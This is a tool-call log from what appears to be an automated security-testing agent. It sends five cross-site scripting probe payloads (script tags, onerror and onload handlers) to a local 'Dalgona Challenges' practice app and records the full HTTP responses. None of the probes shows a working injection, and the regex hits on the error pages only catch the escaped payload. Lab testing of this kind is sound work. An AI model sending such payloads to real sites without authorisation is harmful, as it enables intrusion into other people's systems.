# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1
- **Identifier**: root_xss_param_inject
- **Call ID**: 3ETPWTsYT1XptewkYhbhWVZG564

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32829
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 8192
method: GET
paths: |-
    /?q=<script>alert('XSS')</script>
    /?search=<img src=x onerror=alert('XSS')>
    /?id=<svg/onload=alert('XSS')>
    /?name=<body onload=alert('XSS')>
    /?input=%3Cscript%3Ealert('XSS')%3C/script%3E
redirect-times: 3
regexp-match: alert\(['"]XSS['"]\)|<script|onerror=|onload=
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /?input=%3Cscript%3Ealert('XSS')%3C/script%3E -> Status: 200, Size: 1090 bytes
[info] [2/5] /?search=<img src=x onerror=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [4/5] /?name=<body onload=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [1/5] /?q=<script>alert('XSS')</script> -> Status: 200, Size: 1090 bytes
[info] [3/5] /?id=<svg/onload=alert('XSS')> -> Status: 200, Size: 1090 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #2: Found regexp 'alert\(['"]XSS['"]\)|<script|onerror=|onload=' in response
[info] Request #2: Found regexp 'alert\(['"]XSS['"]\)|<script|onerror=|onload=' in response
[info] Request #4: Found regexp 'alert\(['"]XSS['"]\)|<script|onerror=|onload=' in response
[info] Request #4: Found regexp 'alert\(['"]XSS['"]\)|<script|onerror=|onload=' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2062589387.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /?input=%3Cscript%3Ealert('XSS')%3C/script%3E
Status: 200
Size: 1090 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:53:37 GMT
Content-Length: 1090


    	<html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/index.css">
            <title>Dalgona Challenges</title>
        </head>

	        <article class="widget widget__login">
	        <div class="widget__content">
	    		<div class="box">
	                <form class="box-form">
	                    <img class="text-img" src="static/img/logo5_white.png">
				        <h1>Dalgona Challenges</h1>
	                    <div class="init-table">
                            <div class="row">
                                <div class="column"><a class="text" type=text href="page"><img src="static/img/cookies/new_star.png" alt="Star" width="150" height="150">Page</a></div>
				            </div>
                        </br>
				        </div>
				        </br>
				        </br>
				        <p></p>
	                </form>
	                </br>
				</div>
	        </div>
	    </html>


--- Request #2 ---
Path: /?search=<img src=x onerror=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /?search=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Regexp Match [alert\(['"]XSS['"]\)|<script|onerror=|onload=]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /?search=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
                                                                    ^~~~~~~~~                           
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


Regexp Match [alert\(['"]XSS['"]\)|<script|onerror=|onload=]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /?search=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
                                                                            ^~~~~~~~~~~~~               
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #4 ---
Path: /?name=<body onload=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Regexp Match [alert\(['"]XSS['"]\)|<script|onerror=|onload=]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
                                                             ^~~~~~~~                           
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


Regexp Match [alert\(['"]XSS['"]\)|<script|onerror=|onload=]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
                                                                    ^~~~~~~~~~~~~               
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #1 ---
Path: /?q=<script>alert('XSS')</script>
Status: 200
Size: 1090 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:53:37 GMT
Content-Length: 1090


    	<html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/index.css">
            <title>Dalgona Challenges</title>
        </head>

	        <article class="widget widget__login">
	        <div class="widget__content">
	    		<div class="box">
	                <form class="box-form">
	                    <img class="text-img" src="static/img/logo5_white.png">
				        <h1>Dalgona Challenges</h1>
	                    <div class="init-table">
                            <div class="row">
                                <div class="column"><a class="text" type=text href="page"><img src="static/img/cookies/new_star.png" alt="Star" width="150" height="150">Page</a></div>
				            </div>
                        </br>
				        </div>
				        </br>
				        </br>
				        <p></p>
	                </form>
	                </br>
				</div>
	        </div>
	    </html>


--- Request #3 ---
Path: /?id=<svg/onload=alert('XSS')>
Status: 200
Size: 1090 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:53:37 GMT
Content-Length: 1090


    	<html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/index.css">
            <title>Dalgona Challenges</title>
        </head>

	        <article class="widget widget__login">
	        <div class="widget__content">
	    		<div class="box">
	                <form class="box-form">
	                    <img class="text-img" src="static/img/logo5_white.png">
				        <h1>Dalgona Challenges</h1>
	                    <div class="init-table">
                            <div class="row">
                                <div class="column"><a class="text" type=text href="page"><img src="static/img/cookies/new_star.png" alt="Star" width="150" height="150">Page</a></div>
				            </div>
                        </br>
				        </div>
				        </br>
				        </br>
				        <p></p>
	                </form>
	                </br>
				</div>
	        </div>
	    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /?input=%3Cscript%3Ealert('XSS')%3C/script%3E      200      1090      
[info] 2      /?search=<img src=x onerror=alert('XSS')>          0        0         
[info] 4      /?name=<body onload=alert('XSS')>                  0        0         
[info] 1      /?q=<script>alert('XSS')</script>                  200      1090      
[info] 3      /?id=<svg/onload=alert('XSS')>                     200      1090      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
